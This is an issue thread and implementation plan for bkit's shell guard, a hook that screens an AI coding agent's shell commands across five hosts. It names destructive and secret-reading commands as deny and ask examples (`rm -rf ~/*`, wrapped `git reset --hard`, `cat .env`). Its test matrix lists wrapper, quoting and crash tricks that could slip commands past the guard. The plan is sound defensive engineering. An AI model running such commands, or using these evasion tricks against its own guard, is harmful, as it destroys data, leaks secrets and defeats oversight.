## Session Prompt — this run's, newer than everything below

#1006 publish=false

## Issue description — oldest

### Narrative

#### Why

The shell guard is the hook (a script the host runs before every shell command an agent wants to run) that refuses dangerous commands, asks the owner about risky ones, and protects secret files. The v6.2 work replaced its text matching with one real command parser. A check of that work (2026-11-17) found the code is simpler, but the rule itself is still written three times:

1. In the hook code: `.bkit/core/hooks/guardrails-deny.js:139`, `guardrails-tiers.js:10-77` and `:104`.
2. As 45 deny patterns for Claude Code: `.bkit/shared/.claude/settings.json:18-64`.
3. As about 80 rows for OpenCode: the `permission.bash` map in `.bkit/shared/.opencode/opencode.json:21`.

The copies have drifted. One example: the pattern list names `rm -rf ~/*`, while the hook code decides the same case with `ROOT_OPERAND` (`guardrails-deny.js:108`).

What follows from the three copies today (findings C7, I2, I6 and I8 in [Review since v6.1.1: tech debt findings and consolidation work](https://github.com/cbartens/bkit/issues/964)):

- **OpenCode.** The new plugin (`.bkit/core/.opencode/plugin/bkit-guardrails.js`) only refuses. Asking and secret-file protection still come from the `permission.bash` map, and the installed OpenCode v2.1.4 marks that map as deprecated. Whether it still applies has not been run.
- **Claude Code.** The hook refuses a force push, but asking is still done by patterns only. A command hidden behind a wrapper, such as `env -u FOO git reset --hard`, is probably not asked about there (read from the patterns, not run).
- **The OpenCode plugin carries code it does not use.** It includes all of `gateguard-engine.js` and `guardrails-shell.js` (1,942 lines) and calls three functions (read, not measured at run time).
- **Two command tokenizers.** `readguard-engine.js:21` has its own beside `lexShell` in `guardrails-shell.js:429`.
- **A template that passes everything.** The template file and the installed file share a name; run directly, the template lets every command through.
- **Small:** `isQuietLiteral` (`guardrails-shell.js:316`) does not cover `/private/tmp`.

### Tasks

#### What changes

- The Claude Code hook and the OpenCode plugin both call `classifyShell`, the same function Codex, Cursor and Antigravity already use, for refuse, ask and secret.
- The pattern lists are either generated from the hook's own tables at install time, or cut down to a short backstop that the docs describe as a backstop.
- The read guard uses `lexShell`; its own tokenizer goes.

### Success Criteria

#### Done when

- A rule change is made in one place, and a test fails when a pattern list disagrees with the hook code.
- The parity test (`guardrails-parity.integration.test.ts`) covers the ask tier on Claude Code and OpenCode with wrapped commands such as `env -u FOO git reset --hard`.
- The deprecated `permission.bash` question is answered by running it on the installed OpenCode, and the answer is written into `.bkit/core/.bkit/providers.md`.
- The full local gate `pnpm bkit:gate:static-unit-integration` is green.

## Risk

A hook that crashes lets the command through, so the patterns are what is left when it does. Cutting them needs that trade stated in the docs. How a hook refusal behaves against a host allow rule has not been checked live (`.bkit/core/.bkit/providers.md:333`).

## Related

- [Shell guard: one private-key rule and one parse per command](https://github.com/cbartens/bkit/issues/999): the small duplicates inside the hook code, done first.
- [Install: settings merge cannot take back a permission bkit shipped](https://github.com/cbartens/bkit/issues/985): matters as soon as the pattern lists shrink.
- [Map each of the five harms to the hook or deny rule that blocks it](https://github.com/cbartens/bkit/issues/764): easier once there is one place to point at.

Line numbers are for `dev` at `138a8e9e1`.

**Audit provenance:** [#964 — Review: tech debt findings and consolidation work](https://github.com/cbartens/bkit/issues/964).

### Derived Test Matrix

No separate test matrix was recorded in this issue.

## Issue comment — posted 2026-11-17T11:36:28.000Z

Owner decisions for this issue, 2026-11-17 (v6.3 run):

- `bkit install` writes the deny and ask rows for each host from the hook's own tables. The hand-written copies (about 45 rows for Claude, about 80 for OpenCode) go.
- The shipped lists stay complete, so a crashed hook still leaves full coverage. They are not cut down to a short backstop.
- Rows that old installs still carry are retired through the retired list built in [#985 — Install: settings merge cannot take back a permission bkit shipped](https://github.com/cbartens/bkit/issues/985). That migration is approved.

## Issue comment — posted 2026-11-24T07:45:48.000Z

2026-11-24 · Tracker organisation

Filed [#1006 — Make shell hooks own the deny, ask and secret rules](https://github.com/cbartens/bkit/issues/1006) as a **Task** under [#1082 — Area: Independent review, verification and recovery](https://github.com/cbartens/bkit/issues/1082) in [v6.3](https://github.com/cbartens/bkit/milestone/19).

The original finding retains its audit provenance in both directions. [#964](https://github.com/cbartens/bkit/issues/964).

Former parent: [#964](https://github.com/cbartens/bkit/issues/964).

Status: Backlog · Priority: High · Size: M.

Filing guide: [#1080 — How to organise work in the tracker](https://github.com/cbartens/bkit/issues/1080).

<!-- tracker-organisation-1080-20261124 -->

## Issue comment — posted 2026-11-24T22:39:36.000Z

2026-11-25 · Area filing review

Filed under Agent permissions and tool safety [#1101](https://github.com/cbartens/bkit/issues/1101). The previous Area was [#1082](https://github.com/cbartens/bkit/issues/1082).

Filing guide: [#1080 — How to organise work in the tracker](https://github.com/cbartens/bkit/issues/1080).

<!-- bkit-area-review-20261125-v2 -->

## Issue comment — posted 2026-11-24T23:37:34.000Z

2026-11-25 · Aligned this description with the well-defined change headings in [#1080 — How to organise work in the tracker](https://github.com/cbartens/bkit/issues/1080). The original evidence and discussion remain available here.

<!-- bkit-guide-form-alignment-20261125 -->

## Plan — docs/plans/202612/1006-make-shell-hooks-plan.md — last committed 2026-12-02T11:40:11.000Z

# Make Shell Hooks Own the Deny, Ask and Secret Rules Implementation Plan

> [!CAUTION]
> **Purpose:** The implementation plan: pre-flight checks, gates, the runbook, verification and rollback.

## Context & Goals

Consolidate bkit's shell guardrails so all five hosts (`claude`, `codex`, `cursor`, `antigravity`, `opencode`) evaluate `deny`, `ask`, and `secret` shell rules through `classifyShell`, while `bkit install` and `bkit upgrade` generate Claude Code and OpenCode shell permission lists directly from the hook's own rule tables (retiring stale shipped rows via `#985`). Eliminate the duplicate tokenizer in `readguard-engine.js` in favour of `lexShell`, trim unused GateGuard and edit/network code from OpenCode's `bkit-guardrails.js` plugin, make unrendered hook templates fail closed on direct execution, add `/private/tmp` to `isQuietLiteral`, and verify deprecated `permission.bash` behaviour live on the installed OpenCode CLI.

**Related Issues:**

- `#1006` — Make shell hooks own the deny, ask and secret rules (open) — https://github.com/cbartens/bkit/issues/1006
- `#985` — Install: settings merge cannot take back a permission bkit shipped (closed) — https://github.com/cbartens/bkit/issues/985
- `#999` — Shell guard: one private-key rule and one parse per command (closed) — https://github.com/cbartens/bkit/issues/999
- `#964` — Review since v6.1.1: tech debt findings and consolidation work (open) — https://github.com/cbartens/bkit/issues/964

### Derived Test Matrix

`Type` is a tier from `docs/testing.md`: Static, Unit, Integration, @live (golden), E2E, fresh-DB replay or Smoke. `Task` is the one runbook task that lands the row's test.

<!-- prettier-ignore -->
| Test description | Type | Target file | Task |
| --- | --- | --- | --- |
| ReadGuard engine uses shared `lexShell` and defines no separate `shellWords` tokenizer | Integration | `.bkit/core/engine/audits/hooks/readguard-parity.integration.test.ts` | 1 |
| ReadGuard tracks a plain shell read whose file operand contains a backslash-escaped space | Integration | `.bkit/core/engine/audits/hooks/readguard-parity.integration.test.ts` | 1 |
| Shell redirects under `/private/tmp/` outside the workspace root stay silent in `isQuietLiteral` | Integration | `.bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts` | 1 |
| Direct execution of an unrendered CJS guardrails hook template exits non-zero and emits no allow JSON | Unit | `.bkit/core/engine/render/parts.test.ts` | 2 |
| Direct import of an unrendered OpenCode guardrails plugin template rejects instead of allowing commands | Unit | `.bkit/core/engine/render/parts.test.ts` | 2 |
| Installed Claude Code hook returns `permissionDecision: "ask"` on wrapped ask-tier and secret-read commands (`env -u FOO git reset --hard`, `cat .env`) | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 3 |
| Installed OpenCode plugin holds ask-tier and secret-read commands once (`env -u FOO git reset --hard`, `cat .env`), allows the identical retry, and still throws every time on deny-tier commands | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 3 |
| Rendered OpenCode guardrails plugin excludes GateGuard file checklists, `KNOWN_WRITERS`, and network-allowlist code | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 3 |
| Five-host verdict parity holds across `deny`, `ask`, and `secret` command tables including wrapped ask-tier commands | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 3 |
| Upgrading an untouched v6.2.0 `.claude/hooks/bkit-guardrails.cjs` driver replaces it with the ask-capable driver, while an edited driver without `"ask"` handling is kept with a warning | Unit | `.bkit/core/engine/install/write.test.ts` | 3 |
| Hook-table permission generator produces complete Claude `Bash(...)` `deny`/`ask` lists and OpenCode `permission.bash` rules with zero hand-written shell rows in `.bkit/shared/` | Unit | `.bkit/core/engine/install/shell-permissions.test.ts` | 4 |
| Drift guard fails whenever a generated Claude or OpenCode permission pattern disagrees with `classifyShell` on representative commands | Unit | `.bkit/core/engine/install/shell-permissions.test.ts` | 4 |
| Fresh install renders generated `permissions.deny`/`ask` in `.claude/settings.json` and `permission.bash` in `.opencode/opencode.json` satisfying all `SHELL_GATES` rows | Integration | `.bkit/core/engine/install/modules/index.integration.test.ts` | 4 |
| Rendered `.opencode/opencode.json` preserves `"git push --force-with-lease*": "ask"` ordering ahead of anywhere-force deny globs | Integration | `.bkit/core/engine/install/modules/opencode.integration.test.ts` | 4 |
| Retiring stale bkit-shipped shell permission entries prunes exact matches in `.claude/settings.json` and preserves consumer-added rules | Unit | `.bkit/core/engine/install/write.test.ts` | 5 |
| Reconciling an old `.opencode/opencode.json` prunes retired bkit-shipped `permission.bash` keys while keeping consumer keys | Integration | `.bkit/core/engine/install/modules/opencode.integration.test.ts` | 5 |
| `bkit upgrade` removes retired shell permission entries and upgrades stale v6.2.0 Claude guardrails drivers end to end | Integration | `.bkit/core/engine/commands/install/upgrade.integration.test.ts` | 5 |
| `checkPermissions` and `checkHooks` validate `.bkit/instructions.md` against hook-generated permissions and split hook parts | Unit | `.bkit/core/engine/tools/instructions-sources.test.ts` | 6 |
| generated OpenCode permission.bash denies git push -fu combined with --force-with-lease | Unit | `.bkit/core/engine/install/shell-permissions.test.ts` | 7 |
| replaces an unedited v6.2.0 OpenCode guardrails driver and warns when an edited driver drops sessionID | Unit | `.bkit/core/engine/install/write.test.ts` | 8 |
| renderOpencodeJson fails closed instead of returning allow-all bash permissions when buildOpencodeShellPermissions throws | Integration | `.bkit/core/engine/install/modules/opencode.integration.test.ts` | 9 |
| path-qualified wrappers like /usr/bin/env do not bypass deny, ask, or Codex key-deny tiers | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 10 |
| double-quoted bash -c scripts with variable expansions still enforce deny, ask, and secret tiers | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 11 |
| the installed OpenCode plugin denies private-key content reads on every call instead of allowing retry | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 12 |
| detectTier2JsonDrift flags missing generated Bash deny and ask rules in .claude/settings.json | Integration | `.bkit/core/engine/checks/before/files.integration.test.ts` | 13 |
| generated Claude and OpenCode rm-root globs do not deny $HOME_CACHE, ${HOME}_tmp or ~backup | Unit | `.bkit/core/engine/install/shell-permissions.test.ts` | 14 |
| ignores unbalanced quotes, closed-stdout redirects, and backgrounded or trailing-pipe shell reads | Integration | `.bkit/core/engine/audits/hooks/readguard-parity.integration.test.ts` | 15 |
| Take over all five installed hooks give one verdict for the same command table from TASK 3 | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 16 |
| Take over path-qualified wrappers like /usr/bin/env do not bypass deny, ask, or Codex key-deny tiers from TASK 10 | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 17 |
| Take over double-quoted bash -c scripts with variable expansions still enforce deny, ask, and secret tiers from TASK 11 | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 18 |
| wrapper long options, env -S variants, bare env -, and eval -- enforce deny, ask, and private-key tiers across all five hosts | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 19 |
| parameter expansions with nested command substitutions or quoted braces still enforce deny, ask, and private-key tiers | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 20 |
| malformed glob operands like [z-a] do not crash guardrails into fail-open bypasses | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 21 |
| ANSI-C quoted commands and operands like bash -c $'...' do not bypass deny, ask, or secret tiers | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 22 |
| env split-string variants and long wrapper options do not bypass deny, ask, or private-key tiers | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 23 |
| package publish with leading pnpm, npm, or bun directory or filter flags returns ask across all five hosts | Integration | `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` | 24 |

## Documentation Consultation

<!-- prettier-ignore -->
| Topic | Recommended path | Applies | Source used (path and section) | Coverage | Gap and action |
| --- | --- | --- | --- | --- | --- |
| architecture | `docs/architecture.md` | yes | `docs/architecture.md` § Package boundaries, § Install Lifecycle (Three Phases), § File placement | covered | None. Shared hook parts belong in `.bkit/core/hooks/` and install-time permission generation belongs in `.bkit/core/engine/install/`. |
| technology | `docs/technology.md` | yes | `docs/technology.md` § Stack, § Build & Output, § Conventions | covered | None. Engine edits require `pnpm build` (`dist/` committed) and `pnpm bkit:generate` mirror regeneration. |
| security | `docs/security.md` | yes | `docs/security.md` § Trust boundaries, § Input validation, § Secrets | covered | None. Shell hooks remain fail-open on malformed payloads while unrendered source templates fail closed when invoked directly. |
| testing | `docs/testing.md` | yes | `docs/testing.md` § Stack, § Tiers this project has, § Where tests live, § Running locally | covered | None. Unit tests use `*.test.ts` and multi-module/hook subprocess checks use `*.integration.test.ts`. |
| host & provider differences | `.bkit/core/.bkit/providers.md` | yes | `.bkit/core/.bkit/providers.md` § Guardrails, § Hooks, § Permissions / auto-approve | partial | OpenCode 2.1.4 `permission.bash` deprecation behaviour was read from binary strings rather than run live; TASK 6 runs it live and updates `.bkit/core/.bkit/providers.md`. |
| migrations | `docs/migrations.md` | yes | `docs/migrations.md` § Migrations (`Retired Claude Code guardrails driver`, `Retired settings entries removed`) | partial | Needs updated rows for retired v6.2.0 Claude guardrails driver and retired shell permission entries (TASK 5). |
| instructions catalog | `.bkit/instructions.md` | yes | `.bkit/instructions.md` `## Hook Text` and `## Permissions`; `.bkit/core/engine/tools/instructions-sources.ts` | partial | Needs updated hook message sources and generated permission groups (TASK 6). |
| data-schema | `docs/data-schema.md` | no — no database or JSONL schema changes | `none` | none | None. |
| design | `docs/design.md` | no — no UI surface | `none` | none | None. |
| observability | `docs/observability.md` | no — no new telemetry rows or log drains | `none` | none | None. |
| deployments | `docs/deployments.md` | no — no CI lane or release workflow changes | `none` | none | None. |

## Reuse Inventory

**Ledger rows:** `1006-settings-rows-generated-from-hook-tables`, `1012-v63-migrations-approved-by-name`

<!-- prettier-ignore -->
| Capability | File | Search performed | Existing candidates | Decision | Justification |
| --- | --- | --- | --- | --- | --- |
| Shared quote-aware shell lexer (`matchParen`, `lexShell`) across guardrails and ReadGuard | `.bkit/core/hooks/shell-lex.js` | `ls .bkit/core/hooks`, `git grep -n "function lexShell" .bkit/core/hooks/`, `git grep -n "function shellWords" .bkit/core/hooks/`, `docs/capabilities.md` | `.bkit/core/hooks/guardrails-shell.js` (embeds `lexShell` alongside 1,000+ lines of edit/network logic); `.bkit/core/hooks/readguard-engine.js` (`shellWords`, duplicate custom tokenizer) | NEW | Reason (b): splicing all of `guardrails-shell.js` into ReadGuard and OpenCode `bkit-guardrails.js` drags `KNOWN_WRITERS` and network-allowlist code into hooks whose contract forbids them; extracting `shell-lex.js` lets all 10 guardrails and ReadGuard hooks share one lexer while deleting `shellWords`. |
| ReadGuard plain-command shell target extraction over `lexShell` | `.bkit/core/hooks/readguard-engine.js` | `git grep -n "shellReadTargets" .bkit/core/hooks/` | `.bkit/core/hooks/readguard-engine.js` — owns `shellReadTargets`, currently calls duplicate `shellWords` | EXTEND | Delete `SHELL_COMPLEX_CHARS` and `shellWords` and read plain single-command words from `lexShell`. |
| `/private/tmp` quiet literal handling in shell-edit detection | `.bkit/core/hooks/guardrails-shell.js` | `git grep -n "isQuietLiteral" .bkit/core/hooks/` | `.bkit/core/hooks/guardrails-shell.js` — `isQuietLiteral` covers `/dev/`, `/tmp/`, `/var/folders/`, `/var/tmp/` | EXTEND | Add `private\/tmp` to the path prefix regex in `isQuietLiteral`. |
| Core shell command unwrapping (`shellCommands`, `stripCommandPrefix`, `operands`, `hookContext`) without edit/network tables | `.bkit/core/hooks/guardrails-cmd.js` | `ls .bkit/core/hooks`, `git grep -n "function shellCommands" .bkit/core/hooks/`, `git grep -n "KNOWN_WRITERS" .bkit/core/hooks/` | `.bkit/core/hooks/guardrails-shell.js` — bundles command unwrapping together with `KNOWN_WRITERS` and `curlWgetHostAllowed` | NEW | Reason (b): OpenCode `bkit-guardrails.js` needs `shellCommands` and `operands` for `classifyShell` (`deny`, `ask`, `secret`) without `KNOWN_WRITERS` or `curlWgetHostAllowed`; splitting `guardrails-cmd.js` from `guardrails-shell.js` trims ~700 unused lines from the OpenCode plugin while keeping one shared parser across all 5 hosts. |
| Guardrails `deny`/`ask`/`secret` advice text and per-host budgets without GateGuard checklists | `.bkit/core/hooks/guardrails-advice.js` | `git grep -n "function composeAdvice" .bkit/core/hooks/`, `git grep -n "ADVICE_BUDGETS" .bkit/core/hooks/` | `.bkit/core/hooks/gateguard-engine.js` — bundles `ADVICE_BUDGETS` and `composeAdvice` with 390 lines of GateGuard first-touch checklists and state | NEW | Reason (b): OpenCode `bkit-guardrails.js` never emits GateGuard file checklists, so splicing `gateguard-engine.js` adds ~390 dead lines; extracting `guardrails-advice.js` shares `ADVICE_BUDGETS` and `composeAdvice` across all 5 guardrails hooks without GateGuard bloat. |
| Five-host `classifyShell` evaluation in Claude Code and OpenCode hooks | `.bkit/core/.claude/hooks/bkit-guardrails.cjs` | `git grep -n "classifyShell" .bkit/core/` | `.bkit/core/hooks/guardrails-tiers.js` (`classifyShell`), `.bkit/core/.claude/hooks/bkit-guardrails.cjs`, `.bkit/core/.opencode/plugin/bkit-guardrails.js` | EXTEND | Splice `guardrails-tiers.js` into Claude and OpenCode guardrails hooks and route `deny`, `ask`, and `secret` verdicts through `classifyShell`. |
| Install-time generation of Claude `Bash(...)` `deny`/`ask` globs and OpenCode `permission.bash` rules from hook tables | `.bkit/core/engine/install/shell-permissions.ts` | `ls .bkit/core/engine/install .bkit/core/engine/render`, `git grep -n "resolveClaudeDerivedAllows" .bkit/core/engine/`, `git grep -n "renderOpencodeJson" .bkit/core/engine/`, `docs/capabilities.md` | `.bkit/core/engine/install/cloud-env.ts` (`resolveClaudeDerivedAllows` derives `WebFetch` and `mcp__` allows from `.agents/context.md`, not shell `deny`/`ask` patterns from hook code) | NEW | Reason (a): no existing engine module reads `.bkit/core/hooks/` rule tables or derives host shell `deny` and `ask` globs; `cloud-env.ts` owns consumer `.agents/context.md` allowlist/MCP extraction with different inputs and callers. |
| Unit and drift tests for hook-table shell permission generation | `.bkit/core/engine/install/shell-permissions.test.ts` | `ls .bkit/core/engine/install/*.test.ts` | Colocated `*.test.ts` files in `.bkit/core/engine/install/` (`write.test.ts`, `cloud-env.test.ts`) | NEW | Reason (a): colocated unit test file for the new `shell-permissions.ts` module per `docs/testing.md` § Where tests live (`*.test.ts` beside its engine module). |
| Retiring stale bkit-shipped settings entries and stale v6.2.0 Claude guardrails drivers on upgrade | `.bkit/core/engine/install/write.ts` | `git grep -n "RETIRED_SETTINGS_ENTRIES" .bkit/core/engine/install/`, `git grep -n "RETIRED_DRIVER_HASHES" .bkit/core/engine/install/` | `.bkit/core/engine/install/write.ts` (`RETIRED_SETTINGS_ENTRIES`, `RETIRED_DRIVER_HASHES`, `EDITED_DRIVER_FIXES`) and `.bkit/core/engine/install/modules/opencode.ts` (`reconcileOpencodeJson`) | EXTEND | Extend `#985`'s retired-settings pruning and `RETIRED_DRIVER_HASHES` to clean up retired shell rows and v6.2.0 Claude guardrails drivers, and record rows in `docs/migrations.md`. |

## Agent Execution Runbook

<!-- bkit:group 1 start -->

### TASK GROUP 1: Shared shell lexer, fail-closed templates, and five-host `classifyShell`

<!-- bkit:task 1 start -->

- [x] **TASK 1:** Extract `shell-lex.js` for ReadGuard and guardrails, delete `shellWords`, and add `/private/tmp` to `isQuietLiteral`
  - **CREATE:** `.bkit/core/hooks/shell-lex.js`: shared quote-aware `matchParen` and `lexShell` part (defaulting `st` and `depth` when omitted so ReadGuard calls `lexShell(cmd)` without evidence state)
  - **UPDATE:** `isQuietLiteral` in `.bkit/core/hooks/guardrails-shell.js`: remove inline `matchParen` and `lexShell` (now spliced from `shell-lex.js`) and add `private\/tmp` to the quiet path regex
  - **UPDATE:** `shellReadTargets` in `.bkit/core/hooks/readguard-engine.js`: remove `SHELL_COMPLEX_CHARS` and `shellWords` and extract plain single-command read words from `lexShell` (ignoring pipes, multi-command lists, subshells, redirects, heredocs, stdin redirects, here-strings, process substitutions, and dynamic words)
  - **UPDATE:** `.bkit/core/.claude/hooks/bkit-readguard.cjs`: splice `shell-lex.js` above `readguard-engine.js`
  - **UPDATE:** `.bkit/core/.cursor/hooks/bkit-readguard.cjs`: splice `shell-lex.js` above `readguard-engine.js`
  - **UPDATE:** `.bkit/core/.codex/hooks/bkit-readguard.cjs`: splice `shell-lex.js` above `readguard-engine.js`
  - **UPDATE:** `.bkit/core/.agents/plugins/bkit/hooks/bkit-readguard.cjs`: splice `shell-lex.js` above `readguard-engine.js`
  - **UPDATE:** `.bkit/core/.opencode/plugin/bkit-readguard.js`: splice `shell-lex.js` above `readguard-engine.js`
  - **UPDATE:** `.bkit/core/.claude/hooks/bkit-guardrails.cjs`: splice `shell-lex.js` above `guardrails-shell.js`
  - **UPDATE:** `.bkit/core/.cursor/hooks/bkit-guardrails.cjs`: splice `shell-lex.js` above `guardrails-shell.js`
  - **UPDATE:** `.bkit/core/.codex/hooks/bkit-guardrails.cjs`: splice `shell-lex.js` above `guardrails-shell.js`
  - **UPDATE:** `.bkit/core/.agents/plugins/bkit/hooks/bkit-guardrails.cjs`: splice `shell-lex.js` above `guardrails-shell.js`
  - **UPDATE:** `.bkit/core/.opencode/plugin/bkit-guardrails.js`: splice `shell-lex.js` above `guardrails-shell.js`
  - **UPDATE:** `.bkit/core/engine/audits/hooks/readguard-parity.integration.test.ts`: assert `readguard-engine.js` has no `shellWords` function and tracks plain shell reads with backslash-escaped spaces across all five hosts
  - **UPDATE:** `.bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts`: assert redirects under `/private/tmp/` outside the workspace root stay silent
  - **READ:** `.bkit/core/engine/render/parts.test.ts`: verify every hook part is referenced by at least two templates and parses cleanly
  - **READ:** `docs/testing.md`: unit vs integration test placement rules
  - **DONE WHEN:** `.bkit/core/hooks/shell-lex.js` is spliced into all ten guardrails and ReadGuard hooks, `readguard-engine.js` defines no `shellWords` tokenizer, `isQuietLiteral` covers `/private/tmp/`, and `readguard-parity.integration.test.ts`, `guardrails-cursor.integration.test.ts`, and `parts.test.ts` pass
  - **TEST FIRST:**
    - `.bkit/core/engine/audits/hooks/readguard-parity.integration.test.ts` `readguard-engine uses lexShell and defines no separate shellWords tokenizer` fails on `readguard-engine.js` still defining `shellWords`
    - `.bkit/core/engine/audits/hooks/readguard-parity.integration.test.ts` `tracks a plain shell read whose path escapes spaces with backslashes` fails on `shellWords` returning null on backslash escapes
    - `.bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts` `redirects under /private/tmp outside the workspace root are silent` fails on `/private/tmp/` targets emitting a shell-edit advisory

<!-- bkit:task 1 end -->

<!-- bkit:task 2 start -->

- [x] **TASK 2:** Fail closed when unrendered guardrails hook templates are executed or imported directly
  - **UPDATE:** `.bkit/core/.claude/hooks/bkit-guardrails.cjs`: guard inside the managed block (above the driver `try`/`catch`) so running the unrendered template without spliced parts throws an unrendered-template error and exits non-zero with empty stdout
  - **UPDATE:** `.bkit/core/.cursor/hooks/bkit-guardrails.cjs`: add the same managed-block unrendered-template guard above the driver `try`/`catch`
  - **UPDATE:** `.bkit/core/.codex/hooks/bkit-guardrails.cjs`: add the same managed-block unrendered-template guard above the driver `try`/`catch`
  - **UPDATE:** `.bkit/core/.agents/plugins/bkit/hooks/bkit-guardrails.cjs`: add the same managed-block unrendered-template guard above the driver `try`/`catch`
  - **UPDATE:** `.bkit/core/.opencode/plugin/bkit-guardrails.js`: add the same managed-block unrendered-template guard so importing the unrendered plugin rejects at load time
  - **UPDATE:** `.bkit/core/engine/render/parts.test.ts`: test that running each unrendered CJS guardrails template on a dangerous payload exits non-zero without emitting an allow verdict and importing the unrendered OpenCode guardrails template rejects
  - **READ:** `.bkit/core/engine/render/parts.ts`: confirm `readTemplate` splices hoisted part functions so the guard is inert in rendered hooks
  - **READ:** `docs/security.md`: fail-open vs fail-closed hook boundary rules
  - **DEPENDS ON:** 1
  - **DONE WHEN:** Running any unrendered `.bkit/core/.../bkit-guardrails.cjs` template directly exits non-zero with no stdout JSON, importing unrendered `.bkit/core/.opencode/plugin/bkit-guardrails.js` rejects, rendered hooks continue to pass `node --check` and fail open on malformed stdin, and `parts.test.ts` passes
  - **TEST FIRST:**
    - `.bkit/core/engine/render/parts.test.ts` `unrendered CJS guardrails templates exit non-zero and emit no allow JSON when run directly` fails on the driver catch swallowing the missing-part ReferenceError and exiting 0
    - `.bkit/core/engine/render/parts.test.ts` `unrendered OpenCode guardrails template rejects when imported directly` fails on the unrendered ES module loading and letting `execute.before` swallow the missing-part ReferenceError

<!-- bkit:task 2 end -->

<!-- bkit:task 3 start -->

- [x] **TASK 3:** Trim OpenCode guardrails parts and route Claude Code and OpenCode through `classifyShell`
  - **CREATE:** `.bkit/core/hooks/guardrails-cmd.js`: command wrappers, `VALUE_OPTIONS`, `shellCommandText`, `shellScriptSource`, `literalOutput`, `cutUtf8`, `heredocSubstitutions`, `shellCommands`, `stripCommandPrefix`, `operands`, `hookContext`, `newEvidence`, `evidenceLimit`, `evidenceExpired`, `EVIDENCE_LIMITS`, and `cpuMs`
  - **CREATE:** `.bkit/core/hooks/guardrails-advice.js`: `ADVICE_BUDGETS`, `adviceSize`, `ADVICE_HOST_LABELS`, `ADVICE_COMMAND_CHARS`, `adviceCommand`, and `composeAdvice` (delegating `fetch`/`edit` block selection only when `shellEditAdvisory` and `selectAdvice` are spliced in)
  - **UPDATE:** `.bkit/core/hooks/guardrails-shell.js`: retain only `usesFetch`, `KNOWN_WRITERS`, `shellEditTargets`, `hasEditEvidence`, `shellEditAdvisory`, `isQuietLiteral`, and `.bkit/allowlist.json` URL-host helpers for the four CJS hosts
  - **UPDATE:** `.bkit/core/hooks/gateguard-engine.js`: remove duplicated `ADVICE_BUDGETS`, `adviceSize`, and `composeAdvice` now owned by `guardrails-advice.js` (or splice `guardrails-advice.js` wherever needed)
  - **UPDATE:** `classifyShell` in `.bkit/core/hooks/guardrails-tiers.js`: guard `usesFetch` and `shellEditTargets` behind `typeof usesFetch === "function"` so OpenCode evaluates `deny`, `ask`, and `secret` without splicing `guardrails-shell.js` or `gateguard-engine.js`
  - **UPDATE:** `bkitGuardrails` in `.bkit/core/.claude/hooks/bkit-guardrails.cjs`: splice `guardrails-advice.js`, `guardrails-cmd.js`, and `guardrails-tiers.js`, call `classifyShell(c, "claude", ctx)` returning `verdict: "deny"` for `deny` and `verdict: "ask"` for `ask` and `secret` (keeping `fetch` and `edit` as `additionalContext`), and update the driver below `// bkit:end` to emit `permissionDecision: result.verdict` for both `"deny"` and `"ask"`
  - **UPDATE:** `bkitGuardrails` in `.bkit/core/.opencode/plugin/bkit-guardrails.js`: splice only `guardrails-advice.js`, `shell-lex.js`, `guardrails-cmd.js`, `guardrails-deny.js`, and `guardrails-tiers.js` (dropping `gateguard-engine.js` and `guardrails-shell.js`), call `classifyShell(c, "opencode", ctx)`, throw every time on `deny`, and hold once per `(sessionID, workdir, command)` with the retry line on `ask` and `secret` so wrapped ask/secret commands stop on first call and allow an intentional retry
  - **UPDATE:** `.bkit/core/.codex/hooks/bkit-guardrails.cjs`: splice `guardrails-advice.js` and `guardrails-cmd.js`
  - **UPDATE:** `.bkit/core/.cursor/hooks/bkit-guardrails.cjs`: splice `guardrails-advice.js` and `guardrails-cmd.js`
  - **UPDATE:** `.bkit/core/.agents/plugins/bkit/hooks/bkit-guardrails.cjs`: splice `guardrails-advice.js` and `guardrails-cmd.js`
  - **UPDATE:** `RETIRED_DRIVER_HASHES` in `.bkit/core/engine/install/write.ts`: add the v6.2.0 `.claude/hooks/bkit-guardrails.cjs` driver sha256 (which ignored `verdict === "ask"`) and update `EDITED_DRIVER_FIXES` to warn when an edited Claude driver lacks `"ask"` handling
  - **UPDATE:** `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts`: assert ask-tier and secret-tier parity across all five hosts including wrapped commands (`env -u FOO git reset --hard`, `cat .env`), OpenCode hold-once retry semantics, and absence of `KNOWN_WRITERS` / `GATE_CONFIG_PATTERNS` in rendered OpenCode `bkit-guardrails`
  - **UPDATE:** `.bkit/core/engine/install/write.test.ts`: test retiring the v6.2.0 `.claude/hooks/bkit-guardrails.cjs` driver and warning on an edited driver missing `"ask"` handling
  - **READ:** `.bkit/core/engine/audits/hooks/gateguard-dogfood.integration.test.ts`: confirm GateGuard hooks still have every symbol they use
  - **DEPENDS ON:** 1, 2
  - **DONE WHEN:** Claude Code and OpenCode hooks both evaluate `deny`, `ask`, and `secret` via `classifyShell`, wrapped ask commands such as `env -u FOO git reset --hard` return `"ask"` on all five hosts in `guardrails-parity.integration.test.ts`, the rendered OpenCode `bkit-guardrails.js` excludes `gateguard-engine.js` and `guardrails-shell.js`, and `guardrails-parity.integration.test.ts` and `write.test.ts` pass
  - **TEST FIRST:**
